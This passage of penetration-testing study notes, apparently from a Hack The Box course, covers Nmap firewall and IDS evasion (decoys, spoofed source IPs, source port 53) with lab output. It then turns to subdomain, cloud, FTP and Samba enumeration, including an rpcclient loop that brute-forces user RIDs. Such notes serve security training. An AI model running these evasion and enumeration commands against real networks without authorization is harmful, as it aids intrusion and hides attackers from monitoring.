- Nmap's TCP ACK scan (`-sA`) method is much harder to filter for firewalls and IDS/IPS systems than regular SYN (`-sS`) or Connect scans (`-sT`) because they only send a TCP packet with only the `ACK` flag. When a port is closed or open, the host must respond with an `RST` flag. Unlike outgoing connections, all connection attempts (with the `SYN` flag) from external networks are usually blocked by firewalls. However, the packets with the `ACK` flag are often passed by the firewall because the firewall cannot determine whether the connection was first established from the external network or the internal network.


#### Detect IDS/IPS
- Unlike firewalls and their rules, detection of IDS/IPS systems is more difficult because these are passive traffic monitoring systems that examine all connections between hosts.
- Several VPS with different IP addresses are recommended to determine if the systems are on the target network during a penetration test.


#### Decoys
- There are cases where sysadmins block specific subnets from different regions to prevent access.
- Nmap has a Decoy scanning method (`-D`) which generates various random IP addresses inserted into the IP header to disguise the origin of the packet sent.
- We can randomly generate (`RND`) a specific number of IP addresses separated by a colon (`:`). Our real IP address is then randomly placed between the generated IP addresses. If our real IP address is not in one of the sources, we never see the replies and the scan is useless.
- Note that the decoys must be alive, otherwise the service on the target may be unreachable due to SYN-flooding security mechanisms.
- Decoys are meant for evading simple IP-based blocking or logging, and is not meant for stealth or anonymity.

```console
aaronamran@htb[/htb]$ sudo nmap 10.129.2.28 -p 80 -sS -Pn -n --disable-arp-ping --packet-trace -D RND:5

Starting Nmap 7.80 ( https://nmap.org ) at 2020-06-21 16:14 CEST
SENT (0.0378s) TCP 102.52.161.59:59289 > 10.129.2.28:80 S ttl=42 id=29822 iplen=44  seq=3687542010 win=1024 <mss 1460>
SENT (0.0378s) TCP 10.10.14.2:59289 > 10.129.2.28:80 S ttl=59 id=29822 iplen=44  seq=3687542010 win=1024 <mss 1460>
SENT (0.0379s) TCP 210.120.38.29:59289 > 10.129.2.28:80 S ttl=37 id=29822 iplen=44  seq=3687542010 win=1024 <mss 1460>
SENT (0.0379s) TCP 191.6.64.171:59289 > 10.129.2.28:80 S ttl=38 id=29822 iplen=44  seq=3687542010 win=1024 <mss 1460>
SENT (0.0379s) TCP 184.178.194.209:59289 > 10.129.2.28:80 S ttl=39 id=29822 iplen=44  seq=3687542010 win=1024 <mss 1460>
SENT (0.0379s) TCP 43.21.121.33:59289 > 10.129.2.28:80 S ttl=55 id=29822 iplen=44  seq=3687542010 win=1024 <mss 1460>
RCVD (0.1370s) TCP 10.129.2.28:80 > 10.10.14.2:59289 SA ttl=64 id=0 iplen=44  seq=4056111701 win=64240 <mss 1460>
Nmap scan report for 10.129.2.28
Host is up (0.099s latency).

PORT   STATE SERVICE
80/tcp open  http
MAC Address: DE:AD:00:00:BE:EF (Intel Corporate)

Nmap done: 1 IP address (1 host up) scanned in 0.15 seconds
```

- Another scenario would be that only individual subnets would not have access to the server's specific services. We can manually specify the source IP address (`-S`) to test.
- Decoys can be used for SYN, ACK, ICMP scans and OS detection scans.
- Example: Testing Firewall Rule vs Scanning by Using Different Source IP

```console
# Testing Firewall Rule
aaronamran@htb[/htb]$ sudo nmap 10.129.2.28 -n -Pn -p445 -O

Starting Nmap 7.80 ( https://nmap.org ) at 2020-06-22 01:23 CEST
Nmap scan report for 10.129.2.28
Host is up (0.032s latency).

PORT    STATE    SERVICE
445/tcp filtered microsoft-ds
MAC Address: DE:AD:00:00:BE:EF (Intel Corporate)
Too many fingerprints match this host to give specific OS details
Network Distance: 1 hop

OS detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 3.14 seconds
```

```console
# Scanning by Using Different Source IP
aaronamran@htb[/htb]$ sudo nmap 10.129.2.28 -n -Pn -p 445 -O -S 10.129.2.200 -e tun0

Starting Nmap 7.80 ( https://nmap.org ) at 2020-06-22 01:16 CEST
Nmap scan report for 10.129.2.28
Host is up (0.010s latency).

PORT    STATE SERVICE
445/tcp open  microsoft-ds
MAC Address: DE:AD:00:00:BE:EF (Intel Corporate)
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Aggressive OS guesses: Linux 2.6.32 (96%), Linux 3.2 - 4.9 (96%), Linux 2.6.32 - 3.10 (96%), Linux 3.4 - 3.10 (95%), Linux 3.1 (95%), Linux 3.2 (95%), AXIS 210A or 211 Network Camera (Linux 2.6.17) (94%), Synology DiskStation Manager 5.2-5644 (94%), Linux 2.6.32 - 2.6.35 (94%), Linux 2.6.32 - 3.5 (94%)
No exact OS matches for host (test conditions non-ideal).
Network Distance: 1 hop

OS detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 4.11 seconds
```


#### DNS Proxying
- By default, Nmap performs a reverse DNS resolution unless specified otherwise. These DNS queries are also passed because the web server is supposed to be found and visited.
- We can specify DNS servers (`--dns-server <ns>,<ns>`) if we are in a demilitarized zone (DMZ), since the company's DNS servers are more trusted than those from the internet.
- Another example is we can use TCP port 53 as source port (`--source-port`) for our scans. If the administrator uses the firewall to control this port and does not filter IDS/IPS properly, the TCP packets will be trusted and pass through.
- Example: SYN-Scan of a Filtered Port vs SYN-Scan From DNS Port

```console
# SYN-Scan of a Filtered Port
aaronamran@htb[/htb]$ sudo nmap 10.129.2.28 -p50000 -sS -Pn -n --disable-arp-ping --packet-trace

Starting Nmap 7.80 ( https://nmap.org ) at 2020-06-21 22:50 CEST
SENT (0.0417s) TCP 10.10.14.2:33436 > 10.129.2.28:50000 S ttl=41 id=21939 iplen=44  seq=736533153 win=1024 <mss 1460>
SENT (1.0481s) TCP 10.10.14.2:33437 > 10.129.2.28:50000 S ttl=46 id=6446 iplen=44  seq=736598688 win=1024 <mss 1460>
Nmap scan report for 10.129.2.28
Host is up.

PORT      STATE    SERVICE
50000/tcp filtered ibm-db2

Nmap done: 1 IP address (1 host up) scanned in 2.06 seconds
```

```console
# SYN-Scan From DNS Port
aaronamran@htb[/htb]$ sudo nmap 10.129.2.28 -p50000 -sS -Pn -n --disable-arp-ping --packet-trace --source-port 53

SENT (0.0482s) TCP 10.10.14.2:53 > 10.129.2.28:50000 S ttl=58 id=27470 iplen=44  seq=4003923435 win=1024 <mss 1460>
RCVD (0.0608s) TCP 10.129.2.28:50000 > 10.10.14.2:53 SA ttl=64 id=0 iplen=44  seq=540635485 win=64240 <mss 1460>
Nmap scan report for 10.129.2.28
Host is up (0.013s latency).

PORT      STATE SERVICE
50000/tcp open  ibm-db2
MAC Address: DE:AD:00:00:BE:EF (Intel Corporate)

Nmap done: 1 IP address (1 host up) scanned in 0.08 seconds
```




## 3. Footprinting {#ch3-footprinting}
### 3.1 Enumeration Principles and Methodology {#ch3.1-enumeration-principles-and-methodology}
- OSINT is an independent procedure that is based exclusively on passive information gathering.
- Enumeration is a loop in which we repeatedly gather information based on what data we already have.
- Questions to answer for enumeration:
  - What can we see?
  - What reasons can we have for seeing it?
  - What image does what we see create for us?
  - What do we gain from it?
  - How can we use it?
  - What can we not see?
  - What reasons can there be that we do not see?
  - What image results for us from what we do not see?
- Three levels of enumeration process: Infrastructure-based enumeration, Host-based enumeration, OS-based enumeration

<table class="default-table">
  <thead>
    <tr>
      <th>Layer</th>
      <th>Description</th>
      <th>Information Categories</th>
    </tr>
  </thead>
  <tbody>
    <tr>
      <td><code>1. Internet Presence</code></td>
      <td>Identification of internet presence and externally accessible infrastructure.</td>
      <td>Domains, Subdomains, vHosts, ASN, Netblocks, IP Addresses, Cloud Instances, Security Measures</td>
    </tr>
    <tr>
      <td><code>2. Gateway</code></td>
      <td>Identify the possible security measures to protect the company's external and internal infrastructure.</td>
      <td>Firewalls, DMZ, IPS/IDS, EDR, Proxies, NAC, Network Segmentation, VPN, Cloudflare</td>
    </tr>
    <tr>
      <td><code>3. Accessible Services</code></td>
      <td>Identify accessible interfaces and services that are hosted externally or internally.</td>
      <td>Service Type, Functionality, Configuration, Port, Version, Interface</td>
    </tr>
    <tr>
      <td><code>4. Processes</code></td>
      <td>Identify the internal processes, sources, and destinations associated with the services.</td>
      <td>PID, Processed Data, Tasks, Source, Destination</td>
    </tr>
    <tr>
      <td><code>5. Privileges</code></td>
      <td>Identification of the internal permissions and privileges to the accessible services.</td>
      <td>Groups, Users, Permissions, Restrictions, Environment</td>
    </tr>
    <tr>
      <td><code>6. OS Setup</code></td>
      <td>Identification of the internal components and systems setup.</td>
      <td>OS Type, Patch Level, Network config, OS Environment, Configuration files, sensitive private files</td>
    </tr>
  </tbody>
</table>


### 3.2 Infrastructure Based Enumeration {#ch3.2-infrastructure-based-enumeration}
#### Domain Information
- Check for SSL certificate from the company's main website. It often includes more than a subdomain.
- Certificate Transparency (RFC 6962) requires certificate authorities to record every digital certificate they issue in audit-proof public logs, so false or maliciously issued certificates for a domain can be detected.
- To output the results in JSON format, run:

```console
curl -s https://crt.sh/\?q\=inlanefreight.com\&output\=json | jq .
```

- We can also filter them by unique subdomains:

```console
curl -s https://crt.sh/\?q\=inlanefreight.com\&output\=json | jq . | grep name | cut -d":" -f2 | grep -v "CN=" | cut -d'"' -f2 | awk '{gsub(/\\n/,"\n");}1;' | sort -u
```

- We can identify hosts directly accessible from the internet and not hosted by third-party providers:

```console
for i in $(cat subdomainlist);do host $i | grep "has address" | grep inlanefreight.com | cut -d" " -f1,4;done
```

- To use Shodan to find devices or systems connected to the internet, we run:

```console
for i in $(cat subdomainlist);do host $i | grep "has address" | grep inlanefreight.com | cut -d" " -f4 >> ip-addresses.txt;done

for i in $(cat ip-addresses.txt);do shodan host $i;done
```

- To check for DNS records, run `dig any inlanefreight.com`.

#### Cloud Resources
- To check for company hosted servers, run:

```console
for i in $(cat subdomainlist);do host $i | grep "has address" | grep inlanefreight.com | cut -d" " -f1,4;done
```

- Often cloud storage is added to the DNS list when used by employees. Another way to find cloud storage is via Google Dorking:

```
intext:name inurl:amazonaws.com
intext:name inurl:blob.core.windows.net
```

- Third-party providers such as domain.glass also tells us about a company's infrastructure.
- We can also use GrayHatWarfare to passively discover what files are stored on a selected cloud storage.

#### Staff
- Employees can be identified on various business networks such as LinkedIn or Xing. Job postings from companies also gives us clues about their infrastructure.
- Check employee's LinkedIn About and Career section.
- Check employee's or organisation's GitHub.


### 3.3 Host Based Enumeration {#ch3.3-host-based-enumeration}
#### FTP
- Runs within the TCP/IP application layer (same layer as HTTP or POP).
- May allow anonymous logins.
- TCP port 21 is for control channel between client and server.
- TCP port 20 is for data channel and transmission.
- Active FTP: Client establishes the connection via TCP port 21 and informs the server which client-side port the server can transmit its responses.
- Passive FTP: Server announces a port through which the client can establish the data channel. Used if firewall protects the client.

#### TFTP (Trivial FTP)
- Simpler than FTP. Does not have user authentication, and uses UDP instead of TCP.
- Unlike the FTP client, TFTP does not have directory listing functionality.

<table class="default-table">
  <thead>
    <tr>
      <th>Commands</th>
      <th>Description</th>
    </tr>
  </thead>
  <tbody>
    <tr>
      <td><code>connect</code></td>
      <td>Sets the remote host, and optionally the port, for file transfers.</td>
    </tr>
    <tr>
      <td><code>get</code></td>
      <td>Transfers a file or set of files from the remote host to the local host.</td>
    </tr>
    <tr>
      <td><code>put</code></td>
      <td>Transfers a file or set of files from the local host onto the remote host.</td>
    </tr>
    <tr>
      <td><code>quit</code></td>
      <td>Exits tftp.</td>
    </tr>
    <tr>
      <td><code>status</code></td>
      <td>Shows the current status of tftp, including the current transfer mode (ascii or binary), connection status, time-out value, and so on.</td>
    </tr>
    <tr>
      <td><code>verbose</code></td>
      <td>Turns verbose mode, which displays additional information during file transfer, on or off.</td>
    </tr>
  </tbody>
</table>


#### vsFTPd and Default Configuration
- One of the most used FTP servers on Linux. Default config is found in `/etc/vsftpd.conf`.
- `/etc/ftpusers` contains a list of users that are denied access to the FTP service.
- As soon as we connect to the vsFTPd server, we can see the response code `220` displayed with the banner, which contains description of the `service` and `version`.
- Usually FTP servers allow `anonymous` access, but if we cannot download files, we could at least list them to get more helpful info.
- Running `status` after being connected via FTP reveals overview of server's settings.
- When the `hide_ids=YES` setting is enabled, UID and GUID representation of the service will be overwritten, and the local usernames will be hidden to prevent brute-force attacks.
- The setting `ls_recurse_enable=YES` allows us to see all the visible content at once when we run `ls -R`.
- Check if we have upload permissions (`put <filename>`) on the FTP server. Especially with web servers, files are synced and developers have quick access to these files.

#### FTP Service Footprinting
- Update Nmap database of NSE scripts: `sudo nmap --script-updatedb`
- To find NSE scripts for FTP on local system, run: `find / -type f -name ftp* 2>/dev/null | grep scripts`
- Standard Nmap scan for FTP port 21: `sudo nmap -sV -p21 -sC -A [TARGET_IP]`
- Netcat or Telnet can also be used to interact with the FTP server: `nc -nv [TARGET_IP] 21` / `telnet [TARGET_IP] 21`
- If the FTP server runs with TLS/SSL encryption, we need a client such as `openssl`: `openssl s_client -connect [TARGET_IP]:21 -starttls ftp`


#### SMB
- A client-server protocol that regulates access to files, directories and other network resources such as printers, routers, or interfaces.
- SMB server can provide arbitrary parts of its local file system as shares. Access rights are defined by `Access Control Lists` (`ACL`).
- ACLs can be controlled in a fine-grained manner based on attributes such as `execute`, `read`, and `full access` for individuals or groups.
- ACLs are based on shares and do not correspond to rights assigned locally on server.


#### Samba and Default Configuration
- Samba is the alternative implementation for SMB server for Unix-based OS. It implements the Common Internet File System (`CIFS`) network protocol. CIFS is a dialect of SMB.

<table class="default-table">
  <thead>
    <tr>
      <th>SMB Version</th>
      <th>Supported</th>
      <th>Features</th>
    </tr>
  </thead>
  <tbody>
    <tr>
      <td><code>CIFS</code></td>
      <td>Windows NT 4.0</td>
      <td>Communication via NetBIOS interface. Primarily aligns with SMB 1. Connections typically occur over TCP ports <code>137</code>, <code>138</code>, and <code>139</code>. Considered outdated but may still be used in specific environments.</td>
    </tr>
    <tr>
      <td><code>SMB 1.0</code></td>
      <td>Windows 2000</td>
      <td>Direct connection via TCP (port <code>445</code>). Considered outdated but may still be used in specific environments.</td>
    </tr>
    <tr>
      <td><code>SMB 2.0</code></td>
      <td>Windows Vista, Windows Server 2008</td>
      <td>Performance upgrades, improved message signing, caching feature. Preferred over older versions in modern infrastructures.</td>
    </tr>
    <tr>
      <td><code>SMB 2.1</code></td>
      <td>Windows 7, Windows Server 2008 R2</td>
      <td>Locking mechanisms</td>
    </tr>
    <tr>
      <td><code>SMB 3.0</code></td>
      <td>Windows 8, Windows Server 2012</td>
      <td>Multichannel connections, end-to-end encryption, remote storage access. Preferred in modern infrastructures.</td>
    </tr>
    <tr>
      <td><code>SMB 3.0.2</code></td>
      <td>Windows 8.1, Windows Server 2012 R2</td>
      <td>-</td>
    </tr>
    <tr>
      <td><code>SMB 3.1.1</code></td>
      <td>Windows 10, Windows Server 2016</td>
      <td>Integrity checking, AES-128 encryption</td>
    </tr>
  </tbody>
</table>

- In v3, Samba server gained ability to be a full member of an AD domain.
- In v4, Samba even provides an AD domain controller. It contains daemons such as SMB server daemon (`smbd`) and NetBIOS message block daemon (`nmbd`).
- The Network Basic Input/Output System (`NetBIOS`) is an API developed by IBM to for computers to connect and share data within a network.
- In a NetBIOS environment, a machine that comes online must register a name (`name registration`), either by reserving its own hostname on the network or through the NetBIOS Name Server (`NBNS`), which was later enhanced into the Windows Internet Name Service (`WINS`).
- Settings for Samba can be viewed by running: `cat /etc/samba/smb.conf | grep -v "#\|\;"`
- Examples of dangerous settings are: `browseable = yes`, `guest ok = yes`, `writable = yes`
- Command to restart the Samba service: `sudo systemctl restart smbd`
- Connecting to share via SMBclient: `smbclient -N -L //[TARGET_IP]` (`-N`: null-session/anonymous access without credentials, `-L`: list server shares)
- SMB allows us to execute local system commands using exclamation mark at the beginning without interrupting the connection: `!<cmd>` (Example: `!ls`, `!cat file.txt`)
- From the admin POV, we can check connections using `smbstatus`, which also displays Samba version, who from which host and which share the client is connected. This is important once we have entered an (isolated) subnet that others can access.
- Example: With domain-level security, the samba server acts as a member of a Windows domain. Each domain has at least one domain controller (DC), usually a Windows NT server providing password authentication. This DC provides the workgroup with a definitive password server. The DC keep track of users and passwords in their own `NTDS.dit` and `Security Authentication Module` (`SAM`) and authenticate each user when they log in for the first time and wish to access another machine's share.

#### Samba Service Footprinting
- Using Nmap: `sudo nmap [TARGET_IP] -sV -sC -p139,445`
- If Nmap does not provide much info, an alternative tool is `rpcclient`, used for manual interaction with SMB and perform MS-RPC functions.
- Remote Procedure Call (RPC) communicates via passing parameters and returning function value. It is central to work-sharing structures in networks and client-server architectures.
- RPCclient usage: `rpcclient -U "" [TARGET_IP]`

<table class="default-table">
  <thead>
    <tr>
      <th>RPCclient Query</th>
      <th>Description</th>
    </tr>
  </thead>
  <tbody>
    <tr>
      <td><code>srvinfo</code></td>
      <td>Retrive server information.</td>
    </tr>
    <tr>
      <td><code>enumdomains</code></td>
      <td>Enumerate all domains deployed in the network.</td>
    </tr>
    <tr>
      <td><code>querydominfo</code></td>
      <td>Provides domain, server, and user info of deployed domains.</td>
    </tr>
    <tr>
      <td><code>netshareenumall</code></td>
      <td>Enumerates all available shares.</td>
    </tr>
    <tr>
      <td><code>netsharegetinfo &lt;share&gt;</code></td>
      <td>Retrieve information for a specific share.</td>
    </tr>
    <tr>
      <td><code>enumdomusers</code></td>
      <td>Enumerate all domain users.</td>
    </tr>
    <tr>
      <td><code>queryuser &lt;RID&gt;</code></td>
      <td>Retrieve information about a specific user.</td>
    </tr>
    <tr>
      <td><code>querygroup &lt;RID&gt;</code></td>
      <td>Retrieve information about a specific group.</td>
    </tr>
  </tbody>
</table>

- To brute force user RIDs, run the following:

```console
for i in $(seq 500 1100);do rpcclient -N -U "" [TARGET_IP] -c "queryuser 0x$(printf '%x\n' $i)" | grep "User Name\|user_rid\|group_rid" && echo "";done
```

- The alternative to brute force user RIDs is the `samrdump.py` Python script from Impacket: `samrdump.py [TARGET_IP]`
- Information obtained from `rpcclient` can also be obtained from using SMBMap (`smbmap -H [TARGET_IP]`) or CrackMapExec (`crackmapexec smb [TARGET_IP] --shares -u '' -p ''`).
- enum4linux-ng can automate most of the queries: `./enum4linux-ng.py [TARGET_IP] -A`


#### NFS
- 







## 4. Information Gathering - Web Edition {#ch4-information-gathering-web-edition}


## 5. Vulnerability Assessment {#ch5-vulnerability-assessment}


## 6. File Transfers {#ch6-file-transfers}


## 7. Shells & Payloads {#ch7-shells-and-payloads}


## 8. Using the Metasploit Framework {#ch8-using-the-metasploit-framework}


## 9. Password Attacks {#ch9-password-attacks}


## 10. Attacking Common Services {#ch10-attacking-common-services}


## 11. Pivoting, Tunneling, and Port Forwarding {#ch11-pivoting-tunneling-and-port-forwarding}


## 12. Active Directory Enumeration & Attacks {#ch12-active-directory-enumeration-and-attacks}


## 13. Using Web Proxies {#ch13-using-web-proxies}


## 14. Attacking Web Applications with Ffuf {#ch14-attacking-web-applications-with-ffuf}

## 15. Login Brute Forcing {#ch15-login-brute-forcing}


## 16. SQL Injection Fundamentals {#ch16-sql-injection-fundamentals}


## 17. SQLMap Essentials {#ch17-sqlmap-essentials}



## 18. Cross-Site Scripting (XSS) {#ch18-cross-site-scripting-xss}


## 19. File Inclusion {#ch19-file-inclusion}


## 20. File Upload Attacks {#ch20-file-upload-attacks}


## 21. Command Injections {#ch21-command-injections}


## 22. Web Attacks {#ch22-web-attacks}


## 23. Attacking Common Applications {#ch23-attacking-common-applications}


## 24. Linux Privilege Escalation {#ch24-linux-privilege-escalation}


## 25. Windows Privilege Escalation {#ch25-windows-privilege-escalation}


## 26. Documentation & Reporting {#ch26-documentation-and-reporting}


## 27. Attacking Enterprise Networks {#ch27-attacking-enterprise-networks}








<table class="default-table">


<br />


<hr />
<section class="text-center" style="margin-top:1.5rem; margin-bottom:1.5rem;">
<p class="mb-1" style="font-style:italic; font-size:1.125rem;">See you in the next Hack.</p>
<p class="mb-0" style="font-weight:700;">@aaronamran</p>
<p class="text-muted small mt-1">August 2026</p>
</section>
<br />
<div class="writeup-nav">
</div>

</div>


